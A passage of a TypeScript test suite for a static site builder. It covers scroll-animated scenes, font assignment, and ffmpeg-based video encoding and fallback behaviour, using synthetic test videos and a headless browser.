      const b1 = await buildRev(cSpec("scroll"));
      expect(await check(b1.outDir)).toEqual(RIGHT);
      const b2 = await buildRev(cSpec("static"));
      expect(b2.page()).not.toContain("runtime/");
      const b2s = await buildRev(cSpec("scroll"), { root: b2.root, dir: "r2" });
      expect(await check(b2s.outDir)).toEqual(RIGHT);
      await rebuildSiteSection({ spec: cSpec("scroll", hero("Let's go")), key: "hero", current: b1.current, outDir: join(b1.root, "r2"), mediaDir: b1.mediaDir, resolveMedia: () => null, fonts: [], defaultFont: null });
      expect(await check(join(b1.root, "r2"))).toEqual(RIGHT);
    } finally { await browser.close(); }
  }, 30_000);

  it.skipIf(!testChromium())("plain text shows in the site's text font and headings in its headline font, with the runtime or without it", async () => {
    const root = tmpDir(), font = (family: string) => { const file = join(root, `${family}.woff2`); writeFileSync(file, family); return { itemId: family, family, files: [{ file, format: "woff2" as const, style: "normal" as const, variable: false, weight: "400" }] }; };
    const spec = { ...cSpec("scroll", `<section><h2>Head</h2><p>Text</p><b class="sc-display">Shown</b><i class="font-display">Picked</i></section>`), fontItemIds: ["Head", "Text"] }, browser = await launchSiteBrowser();
    try {
      const tab = await browser.newPage();
      for (const mode of ["scroll", "static"] as const) {
        const { outDir } = await buildRev({ ...spec, mode }, { root, dir: mode, fonts: [font("Head"), font("Text")] });
        await tab.goto(`file://${join(outDir, "index.html")}`);
        expect(await tab.evaluate(`["h2", "p", ".sc-display", ".font-display"].map((s) => getComputedStyle(document.querySelector(s)).fontFamily.split(",")[0])`), mode).toEqual(["Head", "Text", mode === "scroll" ? "Head" : "Text", "Head"]);
      }
    } finally { await browser.close(); }
  }, 30_000);

  it.skipIf(!testChromium())("a scene opens on its first step before the runtime arrives, follows the scroll after it, and hides nothing without script", async () => {
    const step = `<section data-sc-act="pin" data-sc-span="2"><div data-sc-stage class="sc-stage relative"><h2 class="opacity-[calc(1_-_var(--sc-p))]">First</h2><h3 class="opacity-[var(--sc-p)]">Second</h3></div></section>`;
    const spec = cSpec("scroll", step), { outDir } = await buildRev(spec), browser = await launchSiteBrowser();
    const READ = `(() => { const o = (s) => Number(getComputedStyle(document.querySelector(s)).opacity); return [o("h2"), o("h3")]; })()`;
    writeFileSync(join(outDir, "probe.html"), readFileSync(join(outDir, "index.html"), "utf8").replace(SCROLL_BODY_TAGS, ""));
    try {
      const tab = await browser.newPage();
      await tab.goto(`file://${join(outDir, "probe.html")}`);
      expect(await tab.evaluate(READ)).toEqual([1, 0]);
      await tab.goto(`file://${join(outDir, "index.html")}`);
      await tab.evaluate("scrollTo(0, innerHeight)");
      await tab.waitForFunction(`${READ}[1] > 0.5`);
      const other = await buildRev(cSpec("scroll", step.replace('data-sc-span="2"', 'data-sc-span="2" class="[--sc-p:.25]"')));
      writeFileSync(join(other.outDir, "probe.html"), other.page().replace(SCROLL_BODY_TAGS, ""));
      await tab.goto(`file://${join(other.outDir, "probe.html")}`);
      expect(await tab.evaluate(READ)).toEqual([0.75, 0.25]);
      // Every kind of scene, read from the rule itself: the three pinned kinds start at 0, a flow scene has no value even inside one of them.
      await tab.setContent(`<style>${SCENE_START_CSS}</style><i data-sc-act="pin"><b data-sc-act="flow"></b></i><i data-sc-act="scrub"></i><i data-sc-act="pan"></i><b data-sc-act="flow"></b>`);
      expect(await tab.evaluate(`[..."ib"].map((s) => [...document.querySelectorAll(s)].map((e) => getComputedStyle(e).getPropertyValue("--sc-p")))`)).toEqual([["0", "0", "0"], ["", ""]]);
      const still = await browser.newPage({ javaScriptEnabled: false });
      await still.goto(`file://${join(outDir, "index.html")}`);
      expect(await still.evaluate(READ)).toEqual([1, 1]);
    } finally { await browser.close(); }
  }, 30_000);
});

const bins = testFfmpeg(), ffmpeg = bins?.ffmpeg;
describe("scrub encode", () => {
  it("scrubEncodeArgs caps length, drops audio, sets GOP 8 and faststart", () => {
    const a = scrubEncodeArgs("/in.mov", "/out.mp4");
    expect([a[a.indexOf("-t") + 1], a[a.indexOf("-g") + 1], a.includes("+faststart"), a.at(-1)]).toEqual([String(SCRUB_MAX_SECONDS), "8", true, "/out.mp4"]);
    for (const f of ["-an", "-sn", "-dn"]) expect(a).toContain(f);
  });

  it.skipIf(!ffmpeg)("encodes faststart MP4 + poster, caches by bytes, and makes odd widths even", async () => {
    const root = tmpDir(), src = join(root, "in.mp4"), cache = join(root, "cache");
    execFileSync(ffmpeg!, ["-nostdin", "-loglevel", "error", "-f", "lavfi", "-i", "testsrc2=size=320x180:rate=24:duration=1", "-f", "lavfi", "-i", "sine=duration=1", "-shortest", "-c:v", "libx264", "-g", "240", "-c:a", "aac", src], { timeout: 60_000, killSignal: "SIGKILL" });
    const a = await encodeScrubVideo(src, cache);
    expect([/scrub-[0-9a-f]{24}-gop8-v2\.mp4$/.test(a.video), statSync(a.poster).size > 0, readFileSync(a.video).subarray(0, 64).toString("latin1").includes("moov")]).toEqual([true, true, true]);
    const mtime = statSync(a.video).mtimeMs;
    expect([await encodeScrubVideo(src, cache, { ffmpeg: "/nonexistent/ffmpeg" }), statSync(a.video).mtimeMs, readdirSync(cache).filter((f) => f.startsWith("."))]).toEqual([a, mtime, []]);

    const odd = join(root, "odd.mov");
    execFileSync(ffmpeg!, ["-nostdin", "-loglevel", "error", "-f", "lavfi", "-i", "color=c=0x3e46ff:size=853x480:rate=24:duration=0.5", "-c:v", "png", odd], { timeout: 60_000, killSignal: "SIGKILL" });
    const encOdd = await encodeScrubVideo(odd, cache);
    expect(execFileSync(bins!.ffprobe, ["-v", "error", "-select_streams", "v:0", "-show_entries", "stream=width,height", "-of", "csv=p=0", encOdd.video], { encoding: "utf8", timeout: 30_000, killSignal: "SIGKILL" }).trim()).toBe("852,480");
  }, 60_000);

  it.skipIf(!ffmpeg)("makes a film that some browsers cannot play into one they can, with its sound, and leaves a good one alone", async () => {
    const root = tmpDir(), deep = join(root, "deep.mp4"), good = join(root, "good.mp4"), cache = join(root, "cache");
    const make = (...a: string[]) => execFileSync(ffmpeg!, ["-nostdin", "-loglevel", "error", "-f", "lavfi", "-i", "testsrc2=size=320x180:rate=24:duration=1", "-f", "lavfi", "-i", "sine=duration=1", "-shortest", "-c:v", "libx264", ...a], { timeout: 60_000, killSignal: "SIGKILL" });
    make("-pix_fmt", "yuv420p10le", "-c:a", "aac", deep); make("-pix_fmt", "yuv420p", "-c:a", "aac", good);
    const film = (await encodePlayVideo(deep, cache))!, streams = execFileSync(bins!.ffprobe, ["-v", "error", "-show_entries", "stream=codec_name,pix_fmt", "-of", "csv=p=0", film], { encoding: "utf8" });
    expect(streams.trim().split("\n")).toEqual(["h264,yuv420p", "aac"]);
    expect(await encodePlayVideo(good, cache)).toBeNull();
    await expect(encodePlayVideo(join(root, "none.mp4"), cache)).rejects.toThrow(ScrubEncodeError);
    const sound = join(root, "sound.mp4");
    execFileSync(ffmpeg!, ["-nostdin", "-loglevel", "error", "-f", "lavfi", "-i", "sine=duration=1", "-c:a", "aac", sound], { timeout: 60_000, killSignal: "SIGKILL" });
    await expect(encodePlayVideo(sound, cache)).rejects.toThrow("no picture");
  }, 60_000);
});

describe("films too heavy for a slow connection", () => {
  const film = { durationS: 6, width: 1080, height: 1920, hasVideo: true, hasAudio: false, videoCodec: "h264", audioCodec: null, pixelFormat: "yuv420p", formatName: "mp4" };
  it("picks out heavy short H.264 films only, never a WebM that may be see-through", () => {
    expect([isHeavyFilm(film, 4_500_000), isHeavyFilm(film, 1_500_000), isHeavyFilm({ ...film, videoCodec: "vp9" }, 4_500_000), isHeavyFilm({ ...film, durationS: 300 }, 400_000_000), isHeavyFilm({ ...film, durationS: null }, 4_500_000), isHeavyFilm({ ...film, extras: true }, 4_500_000)]).toEqual([true, false, false, false, false, false]);
  });
  const make = (out: string, src: string, ...a: string[]) => execFileSync(ffmpeg!, ["-nostdin", "-loglevel", "error", "-f", "lavfi", "-i", src, ...a, "-c:v", "libx264", "-pix_fmt", "yuv420p", out], { timeout: 60_000, killSignal: "SIGKILL" });
  const facts = (f: string, entries: string) => execFileSync(bins!.ffprobe, ["-v", "error", "-show_entries", entries, "-of", "csv=p=0", f], { encoding: "utf8", timeout: 30_000, killSignal: "SIGKILL" }).trim().split("\n");
  const NOISE = "testsrc2=size=640x360:rate=24:duration=1,noise=alls=";
  it.skipIf(!ffmpeg)("serves a clearly lighter copy of the same size and length, with every sound track as it was", async () => {
    const root = tmpDir(), heavy = join(root, "heavy.mp4"), wide = join(root, "wide.mp4"), cache = join(root, "cache");
    make(heavy, `${NOISE}12:allf=t`, "-f", "lavfi", "-i", "anullsrc=d=1", "-f", "lavfi", "-i", "sine=duration=1", "-map", "0:v", "-map", "1:a", "-map", "2:a", "-disposition:a:0", "0", "-disposition:a:1", "default", "-metadata:s:a:0", "language=eng", "-metadata:s:a:1", "language=fre", "-metadata", "location=+37.5000-122.5000/", "-metadata", "title=Home", "-t", "1", "-c:a", "aac", "-crf", "4");
    make(wide, "testsrc2=size=2560x1440:rate=24:duration=0.5,noise=alls=8:allf=t", "-crf", "6");
    const light = (await encodePlayVideo(heavy, cache))!, seen = "stream=codec_name,width,height,nb_frames:stream_disposition=default:stream_tags=language";
    expect(statSync(light).size).toBeLessThan(statSync(heavy).size * 0.8);
    expect(facts(light, seen)).toEqual(facts(heavy, seen));
    expect([facts(heavy, "format_tags=location,title"), facts(light, "format_tags=location,title")]).toEqual([["Home,+37.5000-122.5000/"], [""]]);
    expect(await encodePlayVideo(heavy, cache)).toBe(light);
    expect(facts((await encodePlayVideo(wide, cache))!, "stream=width,height")).toEqual(["2560,1440"]);
  }, 60_000);
  it.skipIf(!ffmpeg)("serves the film as it is when a copy saves too little, takes too long or has nowhere to go", async () => {
    const root = tmpDir(), heavy = join(root, "heavy.mp4"), noisy = join(root, "noisy.mp4"), blocked = join(root, "blocked"), cache = join(root, "cache");
    make(heavy, `${NOISE}12:allf=t`, "-crf", "4"); make(noisy, `${NOISE}40:allf=t`, "-crf", "23"); writeFileSync(blocked, "a file, not a folder");
    expect([await encodePlayVideo(noisy, cache), await encodePlayVideo(noisy, cache), await encodePlayVideo(heavy, cache, { timeoutMs: 1 }), await encodePlayVideo(heavy, blocked)]).toEqual([null, null, null, null]);
    expect(readdirSync(cache).filter((f) => f.startsWith("."))).toEqual([]);
  }, 60_000);
  it.skipIf(!ffmpeg)("serves the film as it is when a copy would lose a picture track, captions or its end", async () => {
    const root = tmpDir(), heavy = join(root, "heavy.mp4"), two = join(root, "two.mp4"), said = join(root, "said.mp4"), cut = join(root, "cut.mp4"), words = join(root, "words.srt"), cache = join(root, "cache");
    const tool = (...a: string[]) => execFileSync(ffmpeg!, ["-nostdin", "-loglevel", "error", ...a], { timeout: 60_000, killSignal: "SIGKILL" });
    make(heavy, `${NOISE}12:allf=t`, "-crf", "4", "-movflags", "+faststart"); writeFileSync(words, "1\n00:00:00,000 --> 00:00:00,900\nHello\n");
    tool("-i", heavy, "-i", heavy, "-map", "0:v", "-map", "1:v", "-c", "copy", two); tool("-i", heavy, "-i", words, "-c", "copy", "-c:s", "mov_text", said);
    const whole = readFileSync(heavy); writeFileSync(cut, whole.subarray(0, Math.floor(whole.length * 0.6)));
    expect([await encodePlayVideo(heavy, cache, { lighten: false }), await encodePlayVideo(two, cache), await encodePlayVideo(said, cache), await encodePlayVideo(cut, cache)]).toEqual([null, null, null, null]);
    expect(await encodePlayVideo(heavy, cache)).not.toBeNull();
  }, 60_000);
  it.skipIf(!ffmpeg)("serves the film as it is when the last two frames never arrived, though the file still states its full length", async () => {
    const root = tmpDir(), whole = join(root, "whole.mp4"), short = join(root, "short.mp4"), cache = join(root, "cache"), parts: number[] = [];
    make(whole, `${NOISE}12:allf=t`, "-crf", "4", "-bf", "0", "-movflags", "+frag_every_frame+dash+global_sidx+delay_moov");
    const b = readFileSync(whole);
    for (let at = 0; at < b.length; at += b.readUInt32BE(at)) if (b.toString("latin1", at + 4, at + 8) === "moof") parts.push(at);
    writeFileSync(short, b.subarray(0, parts.at(-2)));
    expect([parts.length, facts(whole, "stream=duration"), facts(short, "stream=duration")]).toEqual([24, ["1.000000"], ["1.000000"]]);
    expect(await encodePlayVideo(whole, cache)).not.toBeNull();
    expect(await encodePlayVideo(short, cache)).toBeNull();
  }, 60_000);
});

describe("films the visitor plays", () => {
  const spec = (html: string, mode: "static" | "scroll" = "static") => scrollSpec({ mode, pages: [{ path: "index", title: "Home", sections: [{ name: "Film", key: "film", html }] }] as SiteSpec["pages"] });
  const PLAYER = `<section><video src="stash:vid_1" controls playsinline></video></section>`;
  const run = async (html: string, encodePlay: (f: string) => Promise<string | null>, mode?: "scroll") => {
    const root = tmpDir("stash-play-"), vid = join(root, "src.mp4"), play = join(root, "play.mp4"); writeFileSync(vid, "raw-video"); writeFileSync(play, "playable");
    const b = await buildSite({ spec: spec(html, mode), outDir: join(root, "r1"), mediaDir: join(root, "media"), fonts: [], defaultFont: null, resolveMedia: (ref) => (ref.itemId === "vid_1" ? { file: vid, bytes: 9 } : null), encodePlay: (f) => encodePlay(f === vid ? play : f) });
    const name = /src="media\/([^"]+\.mp4)"/.exec(readFileSync(join(root, "r1/index.html"), "utf8"))![1]!;
    return { warnings: b.warnings, film: readFileSync(join(root, "media", name), "utf8") };
  };
  it("serves the copy every browser can play, on a still page and on a scrolling one", async () => {
    expect((await run(PLAYER, async (f) => f)).film).toBe("playable");
    expect((await run(PLAYER, async (f) => f, "scroll")).film).toBe("playable");
  });
  it("never passes a film that follows the scroll through a second time, on a build or a section rebuild", async () => {
    const root = tmpDir("stash-scrub-once-"), vid = join(root, "src.mp4"), enc = join(root, "enc.mp4"), poster = join(root, "enc.jpg"), again: string[] = [];
    writeFileSync(vid, "raw-video"); writeFileSync(enc, "scrub-video"); writeFileSync(poster, Buffer.from([0xff, 0xd8, 0xff, 0xd9]));
    const io = { resolveMedia: () => ({ file: vid, bytes: 9 }), encodeScrub: async () => ({ video: enc, poster }), encodePlay: async (f: string) => { again.push(f); return null; } };
    const films = (dir: string) => readdirSync(dir).filter((f) => f.endsWith(".mp4")).map((f) => readFileSync(join(dir, f), "utf8"));
    const act = (html: string) => scrollSpec({ pages: [{ path: "index", title: "Home", sections: [{ key: "act", name: "Act", html }] }] });
    const built = await buildRev(act(SCROLL_HERO), io);
    expect([again, films(built.mediaDir)]).toEqual([[], ["scrub-video"]]);
    const still = await buildRev(act(`<section><p>Still</p></section>`), io);
    await rebuildSiteSection({ ...io, spec: act(SCROLL_HERO), key: "act", current: still.current, outDir: join(still.root, "r2"), mediaDir: still.mediaDir, fonts: [], defaultFont: null });
    expect([again, films(still.mediaDir)]).toEqual([[], ["scrub-video"]]);
  });
  it("still makes a film playable, but never lighter, when it could not be made ready to follow the scroll", async () => {
    const asked: unknown[] = [], root = tmpDir("stash-scrub-failed-"), vid = join(root, "src.mp4"); writeFileSync(vid, "raw-video");
    const io = { resolveMedia: () => ({ file: vid, bytes: 9 }), encodeScrub: async () => null, encodePlay: async (f: string, o?: { lighten?: boolean }) => { asked.push([f === vid, o?.lighten]); return null; } };
    const page = (html: string) => scrollSpec({ pages: [{ path: "index", title: "Home", sections: [{ key: "act", name: "Act", html }] }] });
    await buildRev(page(SCROLL_HERO), io); await buildRev(page(PLAYER), io);
    expect(asked).toEqual([[true, false], [true, true]]);
  });
  it("never lightens a file that follows the scroll when a player elsewhere on the page asks for it under another name", async () => {
    const root = tmpDir("stash-two-names-"), vid = join(root, "src.mp4"), light = join(root, "light.mp4"); writeFileSync(vid, "raw-video"); writeFileSync(light, "light-video");
    const io = { resolveMedia: () => ({ file: vid, bytes: 9 }), encodeScrub: async () => null, encodePlay: async (_: string, o?: { lighten?: boolean }) => (o?.lighten ? light : null) };
    const two = (first: string, second: string) => scrollSpec({ pages: [{ path: "index", title: "Home", sections: [{ key: "a", name: "A", html: first }, { key: "b", name: "B", html: second }] }] });
    for (const [a, b] of [[SCROLL_HERO, PLAYER], [PLAYER, SCROLL_HERO]] as const) {
      const built = await buildRev(two(a.replaceAll("stash:vid_1", "stash:vid_1#assets[0]"), b.replaceAll("stash:vid_1", "stash:vid_1#assets[00]")), io);
      const films = readdirSync(built.mediaDir).filter((f) => f.endsWith(".mp4")).map((f) => readFileSync(join(built.mediaDir, f), "utf8"));
      expect(films).toEqual(["raw-video", "raw-video"]);
    }
  });
  it("keeps the original and says so when the film cannot be converted", async () => {
    const r = await run(PLAYER, async () => { throw new ScrubEncodeError("no"); });
    expect([r.film, r.warnings.includes(PLAY_FALLBACK_WARNING)]).toEqual(["raw-video", true]);
  });

  it("patch 7: early seeked cancels fallback timer and destroy detaches listeners and pending timer", async () => {
    const src = readFileSync(join(SCROLL_RUNTIME_DIR, "scrollcraft.js"), "utf8");
    const { runInNewContext } = await import("node:vm");
    const loadClipStart = src.indexOf("function loadClip(V)");
    const loadClipEnd = src.indexOf("// ---- image sequence", loadClipStart);
    const cleanupStart = src.indexOf("for (var v = 0; v < playheads.length; v++)");
    const cleanupEnd = src.indexOf("var at = global.ScrollCraft.instances", cleanupStart);
    expect(loadClipStart).toBeGreaterThan(0);
    expect(loadClipEnd).toBeGreaterThan(loadClipStart);
    expect(cleanupStart).toBeGreaterThan(loadClipEnd);
    expect(cleanupEnd).toBeGreaterThan(cleanupStart);
    const snippet = `
      ${src.slice(loadClipStart, loadClipEnd)}
      function destroyClips() { ${src.slice(cleanupStart, cleanupEnd)} }
      ({ loadClip, destroyClips });
    `;
    const runScenario = async (fireSeekedBeforeDestroy: boolean) => {
      const listeners = new Map<string, () => void>();
      const removed: string[] = [];
      const cleared: number[] = [];
      const classes: string[] = [];
      let nextTimer = 100;
      const timerCbs: (() => void)[] = [];
      const el = {
        getAttribute: (k: string) => (k === "data-sc-src" ? "/clip.mp4" : null),
        addEventListener: (ev: string, fn: () => void) => { listeners.set(ev, fn); },
        removeEventListener: (ev: string) => { removed.push(ev); listeners.delete(ev); },
        classList: { add: (c: string) => classes.push(c) },
        pause: () => {},
        removeAttribute: () => {},
        load: () => {},
        preload: "",
        muted: false,
        playsInline: false,
        src: "",
      };
      const V = { el, host: { classList: { add: (c: string) => classes.push(c) } }, loading: false, painted: false };
      const ctx = {
        scDead: false,
        reduce: false,
        isMobile: () => false,
        read: () => {},
        primeClip: () => {},
        playheads: [V],
        fetch: async () => ({ ok: true, blob: async () => ({}) }),
        URL: { createObjectURL: () => "blob:test", revokeObjectURL: () => {} },
        setTimeout: (fn: () => void) => { timerCbs.push(fn); return ++nextTimer; },
        clearTimeout: (id: number) => { cleared.push(id); },
      };
      const api = runInNewContext(snippet, ctx) as { loadClip: (v: unknown) => void; destroyClips: () => void };
      api.loadClip(V);
      await new Promise((r) => setTimeout(r, 10));
      if (fireSeekedBeforeDestroy) {
        listeners.get("seeked")!();
        expect(cleared).toEqual([101]);
        expect(classes).toEqual(["sc-has-clip", "sc-has-clip"]);
      } else {
        ctx.scDead = true;
        api.destroyClips();
        expect(cleared).toEqual([101]);
        expect(removed).toEqual(["loadedmetadata", "seeked"]);
        timerCbs.forEach((fn) => fn());
        expect(classes).toEqual([]);
      }
    };
    await runScenario(true);
    await runScenario(false);
  });
});
